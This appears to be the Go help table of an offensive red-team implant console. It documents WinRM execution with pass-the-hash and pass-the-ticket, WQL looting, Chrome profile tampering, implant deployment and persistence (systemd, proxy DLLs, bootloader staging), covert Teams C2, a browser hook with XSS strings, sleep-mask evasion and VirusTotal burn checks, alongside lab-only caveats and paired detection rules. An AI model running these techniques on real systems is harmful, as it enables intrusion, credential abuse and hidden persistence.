			{"<pass|nthash|-|-env>", "plaintext password, a 32-hex NT hash (pass-the-hash; LM:NT also accepted), \"-\" for $RD_SMB_CRED, or -env"},
			{"<command…>", "the command to run remotely (everything after the flags; use -- to pass a command with its own --flags)"},
		},
		optional: []helpArg{
			{"--shell cmd|powershell", "remote interpreter (default cmd; powershell is wrapped/encoded)"},
			{"--https", "use HTTPS/5986 instead of HTTP/5985"},
			{"--port <n>", "WinRM port (default 5985, or 5986 with --https)"},
			{"--insecure", "skip TLS cert verification (lab)"},
			{"--basic", "HTTP Basic auth instead of NTLMv2 (requires --https)"},
			{"--domain <d>", "NTLM auth domain (NetBIOS or FQDN)"},
			{"--timeout <sec>", "per-operation timeout (default 60)"},
			{"--via <peer[,peer]>", "tunnel the WinRM transport through mesh peer(s) — see note"},
			{"--kerberos / --krb", "authenticate with Kerberos/SPNEGO instead of NTLM (implied by any flag below)"},
			{"--realm <R>", "Kerberos realm, conventionally UPPER-CASE (CORP.LOCAL)"},
			{"--kdc <host[:port]>", "domain controller to get the ticket from (needed when DNS SRV is unusable)"},
			{"--spn <spn>", "override the service principal (default HTTP/<host>)"},
			{"--ccache <path>", "use an existing credential cache (kinit/getTGT.py/Rubeus); also honours $KRB5CCNAME. QUIET: no AS-REQ, so no 4768 on the DC"},
			{"--keytab <path>", "use a keytab file (service/machine accounts)"},
			{"--", "end of flags; the command follows verbatim"},
		},
		examples: []string{
			"winrm dc01.corp.local admin -env --shell powershell -- Get-Process",
			"winrm 10.0.0.5 svc_adm 31d6cfe0d16ae931b73c59d7e0c089c0 whoami /all   # NTLM pass-the-hash",
			"winrm dc01.corp.local svc 31d6cfe0d16ae931b73c59d7e0c089c0 --kerberos --realm CORP.LOCAL --kdc 10.0.0.1 -- whoami   # overpass-the-hash",
			"winrm dc01.corp.local svc - --kerberos --realm CORP.LOCAL --ccache /tmp/krb5cc_svc -- whoami   # pass-the-ticket",
			"winrm 10.0.0.5 svc_adm -env --https --insecure whoami /all",
			"winrm 10.0.0.5 svc_adm -env --via 12D3KooW...hopPeer -- whoami /all",
		},
		note: "ACTIVE remote code execution — authorized lab/engagement only. The SMB-less alternative to netshare/psexec: " +
			"same no-445 property as WMI/DCOM, on a pure-Go transport. THREE auth paths on ONE credential form " +
			"(pass|nthash|-|-env, the same the smb command takes): NTLMv2 with a password; NTLMv2 PASS-THE-HASH from an NT " +
			"hash (pkg/ntlmv2, MS-NLMP, KAT-verified against the spec vectors and end-to-end against a verifying server); or " +
			"KERBEROS/SPNEGO with --kerberos (pkg/krbauth), which matters where NTLM is disabled on the listener and is " +
			"QUIETER there — an NTLM logon to WinRM is itself the anomaly. Kerberos ticket sources by precedence: ccache " +
			"(--ccache/$KRB5CCNAME, reuses an existing ticket so NO 4768 lands on the DC) > keytab > NT hash " +
			"(OVERPASS-THE-HASH: the hash is the RC4-HMAC long-term key) > password. krb5.conf is built in memory — nothing " +
			"is written to disk. Rest-gaps (surfaced in the report): Kerberos is KAT/config-verified only (the AS-REQ/AP-REQ " +
			"wire legs were not run against a real KDC); Kerberos needs the host addressed by its REGISTERED SPN (an IP " +
			"literal or CNAME has none → error, no silent NTLM downgrade); overpass-the-hash needs RC4-HMAC still accepted; " +
			"a password/keytab/hash AS-REQ leaves 4768 on the DC; clock skew >5 min fails; --basic is password-only by nature " +
			"and is refused with a hash or with --kerberos; CredSSP and WMI/DCOM exec are not wired (no pure-Go DCOM stack — " +
			"see pkg/recon/wmi.go). --via tunnels the 5985/5986 transport through mesh peers (TLS is negotiated over " +
			"the tunnel for --https) so a box with no route to the target can still exec — the FORWARD peer makes the real " +
			"WinRM connection, so its host/EDR sees the traffic (documented OPSEC trade-off). Loud: WinRM exec logs Windows " +
			"Security 4624 (Type 3) + WSMan/PowerShell operational events — paired with detection/sigma/winrm_exec.yml. Prefer -env ($RD_SMB_CRED).",
	},
	"wql": {
		tagline: "WMI/WQL looting & recon over the WinRM channel",
		synopsis: []string{
			"wql list",
			"wql <host> <user> <pass|-env> [--namespace N] [--format json|list|table|csv|count] [--https] [--port N] [--insecure] [--basic] [--domain D] [--timeout SEC] <canned-name>",
			"wql <host> <user> <pass|-env> [flags] --raw \"SELECT ... FROM ...\"",
		},
		required: []helpArg{
			{"<host>", "target host running the WinRM listener (5985/5986)"},
			{"<user>", "username (bare; domain supplied via --domain)"},
			{"<pass|nthash|-|-env>", "plaintext password, a 32-hex NT hash (pass-the-hash; LM:NT also accepted), \"-\" for $RD_SMB_CRED, or -env"},
			{"<canned-name | --raw>", "a canned query short name (see `wql list`) or --raw with an explicit WQL SELECT"},
		},
		optional: []helpArg{
			{"list", "print the canned-query catalog (no host/credential needed)"},
			{"--raw \"WQL\"", "run an explicit WQL SELECT (single-quote string literals; no double quotes)"},
			{"--namespace <ns>", "WMI namespace, e.g. root\\SecurityCenter2 (default root\\cimv2; overrides a canned query's namespace)"},
			{"--format <f>", "json (default) | list | table | csv | count"},
			{"--https", "use HTTPS/5986 instead of HTTP/5985"},
			{"--port <n>", "WinRM port (default 5985, or 5986 with --https)"},
			{"--insecure", "skip TLS cert verification (lab)"},
			{"--basic", "HTTP Basic auth instead of NTLMv2 (requires --https)"},
			{"--domain <d>", "NTLM auth domain (NetBIOS or FQDN)"},
			{"--timeout <sec>", "per-operation timeout (default 60)"},
		},
		examples: []string{
			"wql list",
			"wql dc01.corp.local admin -env av",
			"wql 10.0.0.5 svc_adm -env --https --insecure vm-detect",
			"wql 10.0.0.5 admin -env --format table services-auto",
			"wql host user -env --raw \"SELECT Name,PathName FROM Win32_Service WHERE StartMode='Auto'\"",
		},
		note: "ACTIVE remote WQL recon — authorized lab/engagement only. Canned queries cover host/VM/domain fingerprint, " +
			"processes/services/drivers, patches, users/logon-sessions (credential hunting), shares/TCP/DNS-cache (network " +
			"looting), AV/EDR (root\\SecurityCenter2), autoruns/scheduled-tasks and read-only WMI-persistence hunting. " +
			"TRANSPORT: queries run as PowerShell Get-CimInstance -Query over the SAME WinRM channel as `winrm` — a WMI/DCOM " +
			"(135 + dynamic RPC) session is NOT opened (documented rest-gap; no pure-Go DCOM stack — see pkg/recon/wmi.go). " +
			"Auth is NTLMv2/Basic-over-HTTPS only. READ-ONLY: StdRegProv auto-logon reads and root\\subscription persistence " +
			"WRITES need WMI method invocation and are out of scope. Loud: emits WSMan/PowerShell-operational + 4624 (Type 3) + " +
			"a 4104 script-block record with the query — paired with detection/sigma/wql_recon.yml. Prefer -env ($RD_SMB_CRED).",
	},
	"tunnel": {
		tagline: "Deploy an isolated web-bundle (.swbn) tunnel via a WebSocket proxy [Browser Attacks]",
		synopsis: []string{
			"tunnel deploy <path_to_.swbn> <ws://proxy:port> [temp|real|auto] [opts]",
			"tunnel revert [profile= backupext=]",
			"tunnel status",
		},
		required: []helpArg{
			{"<path_to_.swbn>", "signed web-bundle path (deploy)"},
			{"<ws://proxy:port>", "WebSocket proxy endpoint (deploy)"},
		},
		optional: []helpArg{
			{"temp|real|auto", "profile mode: throwaway (temp), user's live profile (real), or pick automatically (auto, default)"},
			{"profile=<name>", "target Chrome profile (default: Default)"},
			{"seed=<hex>", "Secure-Preferences HMAC seed — needed for real mode on Google Chrome (Chromium uses empty); see rest-gap in secureprefs.go"},
			{"sid=<SID>", "device id for device-bound MACs (Windows machine SID)"},
			{"force=1", "edit the profile even if Chrome is running (destructive)"},
			{"backupext=<ext>", "backup file suffix (default: raccbak)"},
		},
		examples: []string{
			"tunnel deploy ./ligolo-iwa.swbn ws://10.0.0.1:443 real profile=Default",
			"tunnel revert",
		},
		note: "Browser Attacks: real mode installs the IWA into the user's live Chrome profile using the SilentChrome technique (Secure-Preferences super-MAC recompute + dev-mode warning snooze). Requires a selected peer (`use <peerID>`).",
	},
	"validate": {
		tagline: "Validate SSH credentials against host(s) before deploy",
		synopsis: []string{
			"validate <host[,host…]> <user> <password|key:/path/to/key>",
		},
		required: []helpArg{
			{"<host[,host…]>", "one or more target hosts (comma-separated)"},
			{"<user>", "SSH username"},
			{"<password|key:/path>", "password, or key:/path/to/private_key"},
		},
		examples: []string{
			"validate 10.0.0.5,10.0.0.6 root hunter2",
		},
	},
	"deploy": {
		tagline: "Deploy the rascal to a host over SSH, scoped to a CIDR/host set",
		synopsis: []string{
			"deploy <host> <user> <password|key:/path> scope=<cidr,host,…> [dir=<path>]",
		},
		required: []helpArg{
			{"<host>", "target host"},
			{"<user>", "SSH username"},
			{"<password|key:/path>", "password, or key:/path/to/private_key"},
			{"scope=<cidr,host,…>", "engagement scope the deployed rascal is confined to"},
		},
		optional: []helpArg{
			{"dir=<path>", "remote install directory"},
		},
		examples: []string{
			"deploy 10.0.0.5 root hunter2 scope=10.0.0.0/24",
		},
		note: "Scope-gated: the deployed rascal refuses actions outside the given scope.",
	},
	"persist": {
		tagline: "Catalogue-driven host persistence: install / remove / reconfigure / discover / ledger / verify-callback / adopt / catalogue / probe / status",
		synopsis: []string{
			"persist install <technique> [--param=value ...] [--staged] [--accept-no-callback]",
			"persist remove <entry-id>  |  persist remove --all --confirm",
			"persist reconfigure <entry-id> --param=value [...] [--staged] [--accept-no-callback]",
			"persist discover",
			"persist adopt <locator>",
			"persist ledger [--all] [--json]",
			"persist verify-callback <entry-id> [--window=<duration>]",
			"persist catalogue [--json]",
			"persist probe  |  persist status",
		},
		required: []helpArg{
			{"<install|remove|reconfigure|discover|ledger|verify-callback|adopt|catalogue|probe|status>", "action to perform"},
		},
		optional: []helpArg{
			{"--param=value", "catalogue parameter for install/reconfigure, e.g. --payload=/opt/.rascal (repeatable)"},
			{"--description=<text>", "systemd-user/systemd-system's own catalogue param (KindText, prose allowed): shown as Description= in the unit file. Left unset, EVERY install writes the SAME fixed sentence (pkg/command/persist_apply.go's systemdUnitDefaultDescription, \"background helper service <16 hex>\") — a cross-deployment correlation IOC one grep finds across every engagement; set a fresh, plausible sentence per engagement instead (never randomised — see `persist catalogue --json`'s own note field). A multi-word value needs quoting (--description=\"a plausible sentence\", understood by this console) or `b64:<base64>` (decoded on this console and the web terminal alike) — typed bare it is refused outright, never silently truncated to its first word"},
			{"--staged", "the running payload was built via the staged cmd/stub path (a baked PSK) — install/reconfigure refuse without this or --accept-no-callback"},
			{"--accept-no-callback", "override that refusal: the payload is deliberately not a rascal and was never going to call home"},
			{"--all", "remove: every entry recorded for the selected peer's host. ledger: every entry in the active engagement, not only the selected host"},
			{"--confirm", "required alongside remove --all — the most destructive thing this tool does; it is refused without it (matches `route test --confirm`'s own convention for a destructive-action gate)"},
			{"--window=<duration>", "verify-callback: how long to wait for a check-in (default 90s — long enough to actually observe something; a window of a second or two is a guaranteed negative, not a measurement)"},
			{"--json", "ledger/catalogue: emit the typed wire shape /api/exec hands the card instead of the human listing — exactly one JSON object, nothing else"},
		},
		examples: []string{
			"persist install systemd-user --payload=/opt/.rascal --staged",
			"persist discover",
			"persist adopt /etc/systemd/system/found-it.service",
			"persist catalogue",
			"persist ledger",
			"persist verify-callback 9f3a21b4c5d6e7f8",
			"persist remove 9f3a21b4c5d6e7f8",
			"persist remove --all --confirm",
		},
		note: "install/remove/reconfigure/discover/adopt need a selected peer (`use <peerID>`); `ledger` and `verify-callback` do not — `ledger` reads this console's own record for the active engagement, or for EVERY engagement at once in ad-hoc mode with none active (said explicitly when that happens, and distinguished from the case where a host is ALSO scoped — ad-hoc still narrows to that host's fingerprint, it only widens the engagement), and `verify-callback` watches the whole mesh for the entry's own recorded peer identity to reappear, rather than dispatching to whichever peer happens to be selected right now. `persist adopt <locator>` re-runs `discover`'s own sweep and claims whichever finding's locator matches exactly, taking it into the ledger so teardown can reach it — it does NOT touch the host, and an unmatched locator names what the sweep DID find rather than claiming \"no such locator\"; an unknown-third-party finding is refused, never claimed. A claimed slot artefact (e.g. a bashrc/zshrc line) is reachable by `persist remove` afterward but NOT removable by this tool — the original file content was never recorded by discover — and adopt says so at the moment of adoption. `persist ledger` is the AUTHORITATIVE teardown view of what is actually on a host, by the ledger's own account; `persist probe` and `persist status` are the legacy, read-only, peer-side checks of the OLD one-technique-per-OS install path and are NOT that record — `status` in particular reports only on that fixed legacy install, never on anything the catalogue installed. install/reconfigure refuse by default unless the payload can prove it has a baked pre-shared key to call home with (sanitizeArgs strips --psk from every persisted definition) — pass --staged for a cmd/stub build, or --accept-no-callback when the payload is deliberately not a rascal. `persist remove --all` is scoped to the SELECTED peer's host only, never the whole engagement in one call — the warning, the nothing-matched case and the completion summary all say so; use `persist ledger --all` to see every host. `verify-callback` waits for a genuinely NEW check-in, not the current session; its own check-in source can MISS one that already happened, so an `absent` result is unconfirmed, never proof the persistence is broken, and a `present` result is likely, not certain, for the identical fingerprint-collision reason. Rest-gap: on non-unix consoles the ledger's cross-process lock is an `O_CREATE|O_EXCL` sidecar file rather than a kernel `flock`. As of Ruling R89 it HAS now been executed on Windows — once, by hand, on one Windows 11 ARM64 host — which found and fixed two real defects in it, so two consoles on one ledger file there is no longer unproven. It is NOT continuously covered: the `test-windows` job in `.github/workflows/ci.yml` is committed but has never run, because no GitHub Action can run on this repository at present (Ruling R153), so that job is the reviewable METHOD and not a second measurement. What remains stated rather than fixed is narrower and is about confidentiality, not correctness: the ledger file is opened 0600, and Windows does not honour a POSIX mode, so the row list — which names every host carrying this engagement's persistence — is protected there only by the inherited NTFS ACL of the user-profile directory it sits in, not by anything this code does.",
	},
	"bootstage": {
		tagline: "Stage a signed bootloader payload on the target's ESP (pre-OS-boot persistence, T1542.003)",
		synopsis: []string{
			"bootstage status  [--target <path>]",
			"bootstage deploy  --cache-id <id> [--target <path>] [--backup <path>] [--extra <id>:<esp-path> …] [--scope <csv>] [--allow-secureboot] [--force] [--dry-run]",
			"bootstage restore [--target <path>] [--backup <path>] [--scope <csv>] [--dry-run]",
		},
		required: []helpArg{
			{"<status|deploy|restore>", "action to perform"},
		},
		optional: []helpArg{
			{"--cache-id <id>", "id of the pre-loaded, signed bootloader payload (deploy) — preload via `bof-preload <b64>` or the armory"},
			{"--target <path>", "ESP bootloader path; autodetected (grubx64.efi / BOOTX64.EFI) if omitted"},
			{"--backup <path>", "where the original is saved; defaults to <target>.original (never clobbered without --force)"},
			{"--extra <id>:<esp-path>", "stage an additional signed artifact (e.g. a rootkit .ko), repeatable"},
			{"--scope <csv>", "engagement allowlist (host/IP); default-deny for the write when set"},
			{"--allow-secureboot", "override the default-deny latch when Secure Boot is ENABLED (brick risk)"},
			{"--force", "overwrite an existing backup / extra artifact"},
			{"--dry-run", "report intent, write nothing"},
		},
		examples: []string{
			"bootstage status",
			"bootstage deploy --cache-id 3f9a… --scope dc01.corp.local --dry-run",
			"bootstage restore",
		},
		note: "Requires a selected peer (`use <peerID>`). Linux/UEFI/root only. DISK-PERSISTENT (contra P4). The rascal only stages operator-supplied bytes — it neither builds nor understands the payload; whether the host actually boots it is UNVERIFIED (validate on your own hardware/OVMF). `deploy` refuses by default when Secure Boot is enabled (unsigned loader = brick). Remove with `bootstage restore`.",
	},
	"rly": {
		tagline: "Deliver the relay transport to this host as a sibling process, then watch and close it",
		synopsis: []string{
			"rly deliver (--from <operator-path> | --kit <path-on-this-host>) --scope <csv> [--as <argv0>] [--arg <sibling-flag> …]",
			"rly status",
			"rly close",
			"rly step [<n> <value> | reset]",
		},
		required: []helpArg{
			{"<deliver|status|close|step>", "action to perform"},
			{"--scope <cidr,host,…>", "deliver: MANDATORY default-deny allowlist; must contain THIS host by name or routable address (127.0.0.1 is refused — every host answers to it)"},
		},
		optional: []helpArg{
			{"--from <operator-path>", "deliver: stream the sibling kit from the operator over the mesh file plane into memory — the only route that is fileless end to end on Linux"},
			{"--kit <path>", "deliver: read a kit already on this host (e.g. staged through an existing loader); the file is NOT removed and `rly close` does not remove it"},
			{"--as <argv0>", "deliver: argv[0] the sibling reports, the memfd label on Linux, the temp-file name elsewhere (default a.out — deliberately not a plausible system name)"},
			{"--arg <flag>", "deliver: an extra flag for the sibling, repeatable (the posture, lifetime, signaling channel and relay host are baked into the kit). FILTERED, not a blind passthrough: -psk/-lots-token are refused because a child's argv is visible in `ps` and recorded in the audit log, and -transport/-bootstrap are refused because Go's flag package lets a later occurrence win — one would produce a sibling with no relay leg, or no pairing, that still reported as delivered"},
		},
		examples: []string{
			"rly deliver --from ./rascal-rly-sleeper --scope web01.corp.local",
			"rly deliver --kit /dev/shm/.k --scope 10.0.4.0/24 --as a.out",
			"rly status",
			"rly close",
			"rly step",
			"rly step 1 .",
			"rly step 2 site",
		},
		note: "Requires a selected peer (`use <peerID>`). `step` is the GUIDED surface and the place to start: " +
			"four decisions in order — the peer, the signaling channel, the lifetime posture, the preset — each " +
			"printed with the reason it matters AT THE MOMENT IT IS MADE, which a flag reference cannot do. One " +
			"invocation settles one decision; it RUNS NOTHING, ending by printing the launch flags and kit recipe " +
			"the four answers amount to, for the operator to apply. Offered on a peer whose kit cannot carry this " +
			"transport it REFUSES and names the sibling route below, rather than failing quietly. Its one dispatch " +
			"is a read-only `info` at step 1, to ask the peer what transport it came up on. The /rly page renders " +
			"the same four steps from the same table in Go, so the two surfaces cannot drift. " +
			"The transport set is fixed at process start, so an agent " +
			"that came up on tcp can never open a relay tunnel itself — the capability is DELIVERED as a second " +
			"rascal built -tags relayalt (`kitgen generate --transport rly+tcp --capset sleeper`) and started in " +
			"bridge mode, which meets this agent on the local mesh over 127.0.0.1. This agent needs no relay " +
			"capability and no change. ⚠ HONESTY: a child of the implant holding a sustained TLS session to a " +
			"conferencing relay is the LOUDEST artefact this whole feature produces — stronger than the " +
			"transport's traffic, because EDR telemetry reads process relationships well — and its paired " +
			"detection rule (detection/sigma/teams_relay_sibling_process.yml) ships with it, with its " +
			"FALSE-POSITIVE RATE UNMEASURED: it has been run against the artefact and against no estate's " +
			"telemetry, so it is an assertion with no number beside it. The sibling binary is its own " +
			"artefact and carries the " +
			"relay strings by necessity. Delivery is OS-ASYMMETRIC: fileless (memfd) on Linux only; on Windows " +
			"and macOS the image is written to a temp file, `rly status` names it and `rly close` removes it. The " +
			"PSK reaches the sibling through the agent's inherited $MESH_PSK and NEVER on argv; an agent started " +
			"with -psk on its command line is refused rather than having its secret copied onto a child's argv, " +
			"and `--arg` is a FILTERED passthrough that refuses -psk, -transport and -bootstrap with the reason. " +
			"A sibling built to the recipe cannot deliver a sibling, but that is BUILD DISCIPLINE and not a " +
			"check — the launcher cannot read the capset of a kit it is handed; what bounds every hop is the " +
			"mandatory default-deny --scope allowlist.",
	},
	"hook": {
		tagline: "Man-in-the-browser: hook a victim's browser, ride its session (victim-facing listener)",
		synopsis: []string{
			"hook start --listen <host:port> [--url <base>] [--transport xhr|lots] [--task-url <url>] [--interval <ms>] [--jitter <pct>]",
			"hook stop | status | list | modules",
			"hook task <session> <module> [arg]",
			"hook loot <session> [--json]",
			"hook payload [--xss]",
			"hook blob <session>",
		},
		required: []helpArg{
			{"--listen <host:port>", "bind address for the VICTIM-FACING listener — no default on purpose; it serves the hook payload and the beacon and nothing else"},
		},
		optional: []helpArg{
			{"--url <base>", "public base URL the hook calls back to, when a redirector fronts the listener (default http://<listen>)"},
			{"--transport xhr|lots", "xhr: one POST carries results up and tasks down (acknowledged). lots: results go out with mode:no-cors and tasks are READ from a CORS-enabled trusted host — unacknowledged, duplicates possible"},
			{"--task-url <url>", "the CORS-enabled trusted URL polled for tasking (lots only); publish the blob from `hook blob` there"},
			{"--interval <ms>", "base beacon period (default 5000)"},
			{"--jitter <pct>", "spread around the interval so the period is not itself a fingerprint (default 30)"},
			{"--json", "raw loot payloads instead of the summary (hook loot)"},
			{"--xss", "also print injection strings per context (hook payload)"},
		},
		examples: []string{
			"hook start --listen 127.0.0.1:8099",
			"hook start --listen 0.0.0.0:8099 --url https://cdn.example --transport lots --task-url https://raw.githubusercontent.com/u/r/main/CHANGELOG.md",
			"hook payload --xss",
			"hook task a1b2c3 mirror /admin/vault",
			"hook loot a1b2c3 --json",
		},
		note: "Needs $MESH_PSK: the channel is AES-GCM under a PSK-derived key and both endpoint paths are PSK-derived, so there is no unsealed fallback and no constant path. HONEST: the derived key is BAKED INTO the payload (a browser cannot recompute argon2id), so anyone who fetches the hook can decrypt that channel — the sealing defeats a network observer, not payload recovery. HttpOnly cookies are never readable, which is why `mirror` rides the session instead of stealing the cookie. The Same-Origin Policy bounds `mirror` to exactly the victim's reach. The hook dies with its tab.",
	},
	"deaddrop-encode": {
		tagline: "Encrypt a bootstrap dead-drop blob (PSK-sealed) for agents to fetch",
		synopsis: []string{
			"deaddrop-encode <ttl> <multiaddr> [multiaddr…] [--image <file.png>]",
		},
		required: []helpArg{
			{"<ttl>", "freshness window, e.g. 1h (Go duration)"},
			{"<multiaddr>", "one or more peer multiaddrs to publish"},
		},
		optional: []helpArg{
			{"--image <file.png>", "also write an IMAGE carrier (payload in the pixel structure) for --deaddrop-image — survives a host that RE-RENDERS the file, e.g. an avatar CDN, which a base64 body does not; capacity 759 bytes"},
		},
		examples: []string{
			"deaddrop-encode 1h /ip4/1.2.3.4/tcp/4001/p2p/12D3KooW…",
			"deaddrop-encode 24h /ip4/1.2.3.4/tcp/4001/p2p/12D3KooW… --image avatar.png",
		},
		note: "Sealed with the local PSK; publish the blob via --deaddrop-http/-doh-txt/-lots/-image/-static. Without the PSK the blob reveals no infra — that holds for the image carrier too, which embeds the same sealed bytes. The image prints its measured limits (downscale floor, cropping, tone changes) after writing.",
	},
	"proxylib": {
		tagline: "Build a proxy DLL/dylib standalone (pkg/proxylib's generator): runs operator code on load and forwards every export a host expects through to the genuine library",
		synopsis: []string{
			"proxylib --mode forward --genuine <path> --host-binary <path> --proxy-name <name> --forward-to <module> [flags]",
			"proxylib --mode stub --host-binary <path> --proxy-name <name> [flags]",
		},
		required: []helpArg{
			{"--mode <forward|stub>", "forward: a genuine library exists, every export it has becomes a forwarder; stub: a true phantom — exports come from --host-binary's own import table instead"},
			{"--host-binary <path>", "the binary that will load the proxy — the SOLE source of target architecture AND platform (PE → Windows DLL, Mach-O → macOS dylib; read from its own header, never a flag)"},
			{"--proxy-name <name>", "the bare file name the library is written as; also the Mach-O -install_name value and, in --mode stub, what is matched against --host-binary's import table"},
		},
		optional: []helpArg{
			{"--genuine <path>", "the real library to re-export; required by --mode forward only (refused by name if ModeForward and missing)"},
			{"--forward-to <name>", "WHAT THE INSTALL WILL ACTUALLY NAME THE MOVED-ASIDE ORIGINAL: the genuine library's own basename plus the exact backup-suffix the persistence install uses, e.g. real.dll + bk7xq -> real.dllbk7xq (Windows, a PE forwarder module name) or libreal.dylib + .bak7 -> libreal.dylib.bak7 (macOS, the LC_REEXPORT_DYLIB name under @loader_path/). Required by --mode forward only. Get this wrong and the proxy forwards to a file nothing ever creates: the dll-proxy/dylib-proxy install refuses it before touching the host (it reads this value back out of the built library), and nothing it refuses is installed — but nothing can repair it except rebuilding with the right value"},
			{"--payload <path>", "what the constructor/DllMain launches on the target"},
			{"--marker <hex>", "engagement marker stamped into the emitted library"},
			{"--out <dir>", "output directory (default: a temp dir)"},
			{"--json", "machine-readable report instead of the text one"},
		},
		examples: []string{
			"proxylib --mode forward --genuine real.dll --host-binary victim.exe --proxy-name proxy.dll --forward-to real.dllbk7xq   # then install with --backup-suffix=bk7xq",
			"proxylib --mode stub --host-binary victim.exe --proxy-name missing.dll --json",
		},
		note: "LOCAL — contacts no peer. macOS proxies (--host-binary is Mach-O) need clang/codesign on THIS console and refuse by name otherwise (no cross-build path); Windows proxies cross-compile anywhere zig is on PATH. There is no --position: this verb only builds a file — placement is the persistence install path's job, which calls the same package. THE TWO VALUES THAT MUST MATCH THE INSTALL: --forward-to has to equal basename(genuine)+backup-suffix (see above), and --payload has to equal the install's own payload param, because the payload is compiled into the library here and the install-time param cannot change what a staged proxy launches. The dll-proxy/dylib-proxy apply reads both back out of the library and refuses a mismatch before it moves anything aside.",
	},
	"teams": {
		tagline: "Unified Microsoft Teams command: setup · inject · msg · read · list",
		synopsis: []string{
			"teams setup  <peer> --chat <chatID>",
			"teams inject <peer> [--cover \"text\"] <command…>",
			"teams msg    (<peer> | --chat <id>) <text…>",
			"teams read   (<peer> | --chat <id>) [--limit N]",
			"teams list",
		},
		required: []helpArg{
			{"<subcommand>", "one of: setup, inject, msg, read, list"},
		},
		optional: []helpArg{
			{"--chat <id>", "target a chat by id directly (msg/read), instead of a bound peer"},
			{"--limit N", "read: number of recent messages to fetch (default 20)"},
		},
		examples: []string{
			"teams setup 12D3KooW… --chat 19:abc…@thread.v2",
			"teams inject 12D3KooW… --cover \"Notes attached\" whoami",
			"teams msg 12D3KooW… running a bit late",
			"teams read --chat 19:abc…@thread.v2 --limit 10",
		},
		note: "`inject` is the covert C2 path (sealed span in Teams' LOCAL log, zero inbound traffic, result over the MESH; needs $MESH_PSK + $LOTS_TOKEN; PSK/AES-GCM auth, not Ed25519 — authorized-lab only). `msg`/`read` are ORDINARY operator→Graph API calls (need a delegated $LOTS_TOKEN with ChatMessage.Send / Chat.Read): benign-looking but NOT covert, and `read` appears as operator-originated Graph traffic. `teams-setup`/`teams-inject` remain as aliases for `teams setup`/`teams inject`.",
	},
	"teams-setup": {
		tagline: "(alias for `teams setup`) Bind a rascal peer to a Teams chat for the covert Teams-log channel",
		synopsis: []string{
			"teams-setup <peer> --chat <chatID>",
		},
		required: []helpArg{
			{"<peer>", "rascal mesh peer id to bind"},
			{"--chat <chatID>", "Graph chat/thread id to inject into"},
		},
		note: "--user <email> resolution is a live-tenant rest-gap (needs delegated Graph + chat creation); create the 1:1 chat and pass its id with --chat. In-memory binding; re-run after a controller restart.",
	},
	"teams-inject": {
		tagline: "(alias for `teams inject`) Inject an AES-GCM-sealed command into a peer's Teams chat (ConvoC2-style)",
		synopsis: []string{
			"teams-inject <peer> [--cover \"text\"] <command…>",
		},
		required: []helpArg{
			{"<peer>", "rascal peer id (must be bound via teams-setup)"},
			{"<command…>", "command line for the rascal to execute"},
		},
		examples: []string{
			"teams-inject 12D3KooW… whoami",
			"teams-inject 12D3KooW… --cover \"Meeting notes attached\" ipconfig /all",
		},
		note: "Command is hidden in an invisible span; the rascal reads it from Teams' LOCAL log (zero inbound traffic) and returns the result over the MESH, never Teams. Secrets via env only: $MESH_PSK (seal key) + $LOTS_TOKEN (delegated Graph token). Authenticity is PSK/AES-GCM, not the operator Ed25519 signature used for mesh commands (same trust model as LoTS) — authorized-lab only.",
	},
	"upload": {
		tagline:  "Upload a local file to the selected peer (libp2p stream)",
		synopsis: []string{"upload <local_path> <remote_path>"},
		required: []helpArg{
			{"<local_path>", "file on the operator host"},
			{"<remote_path>", "destination path on the peer"},
		},
	},
	"download": {
		tagline:  "Download a file from the selected peer (libp2p stream)",
		synopsis: []string{"download <remote_path> <local_path>"},
		required: []helpArg{
			{"<remote_path>", "file on the peer"},
			{"<local_path>", "destination path on the operator host"},
		},
	},
	"vncbof": {
		tagline:  "Run the VNC BOF (interactive screen access) on a peer",
		synopsis: []string{"vncbof <linux|linux-arm64|windows> <connect|bind> <host> <port>"},
		required: []helpArg{
			{"<linux|linux-arm64|windows>", "target platform"},
			{"<connect|bind>", "connection mode"},
			{"<host>", "peer/host for the VNC leg"},
			{"<port>", "port for the VNC leg"},
		},
	},
	"sleepmask": {
		tagline:  "Ekko-style sleep-mask BOF: RC4-encrypt a region during sleep (Windows/x64)",
		synopsis: []string{"sleepmask", "sleepmask <base-hex> <size> [sleep_ms]"},
		optional: []helpArg{
			{"<base-hex>", "region base address to mask, hex (e.g. 0x1d0a0000); omit for self-test"},
			{"<size>", "region size in bytes (default 4096 in self-test)"},
			{"<sleep_ms>", "mask/sleep duration in ms (default 1000)"},
		},
		note: "Windows/x64 only. Flips the region RW, RC4-encrypts it in place (ADVAPI32!SystemFunction032), " +
			"sleeps, decrypts, restores RX — on a timer-queue worker while the caller parks. With no args it runs " +
			"the self-verifying test mode (allocates + masks its OWN region, proves the round-trip). " +
			"HONEST SCOPE: masks ONLY the target region — the Go runtime image, goroutine stacks and heap stay " +
			"RX-mapped (a pure-Go implant cannot self-encrypt its own live runtime). Paired detection: " +
			"detection/sigma/sleep_mask_page_flip.yml.",
	},
	"discover": {
		tagline:  "Enumerate lateral movement targets from a peer's position",
		synopsis: []string{"discover"},
		note:     "Takes no arguments; requires a selected peer (`use <peerID>`).",
	},

	"bluecheck": {
		tagline: "Watch rascal SHA-256 hashes for VirusTotal exposure (burn detection)",
		synopsis: []string{
			"bluecheck [status]",
			"bluecheck check",
			"bluecheck enable | disable",
			"bluecheck watch <dir> | unwatch <dir>",
			"bluecheck add <sha256> [label] | rm <sha256>",
			"bluecheck interval <minutes> | tier <free|pro>",
			"bluecheck webhook <list|add|rm|test> [args]",
			"bluecheck on-burn <notify|rebuild|morph>",
			"bluecheck rebuild-config <spec.json> | inventory",
			"bluecheck rebuild [spec.json] | morph <sha256> | history",
		},
		optional: []helpArg{
			{"status", "show monitor state + tracked artifacts (default)"},
			{"check", "force an immediate VirusTotal recheck"},
			{"enable | disable", "toggle periodic checks"},
			{"watch <dir>", "watch a folder (scanned one level deep)"},
			{"unwatch <dir>", "stop watching a folder"},
			{"add <sha256> [label]", "track a hash manually"},
			{"rm <sha256>", "untrack a manual hash"},
			{"interval <minutes>", "check cadence (0 = manual-only)"},
			{"tier <free|pro>", "rate-limit tier (free ~4/min, 500/day)"},
			{"webhook add <slack|discord|teams> <url>", "add a notify webhook"},
			{"webhook rm <index>", "remove a webhook by list index"},
			{"webhook list | test", "list (masked) or send a test notification"},
			{"on-burn <notify|rebuild|morph>", "reaction on a clean→burned transition (default notify)"},
			{"rebuild-config <spec.json>", "controller-side build recipe for auto-rebuild"},
			{"inventory", "refresh + show the peer→binary-hash map (via `info`)"},
			{"rebuild [spec.json]", "force a local rebuild now (no push)"},
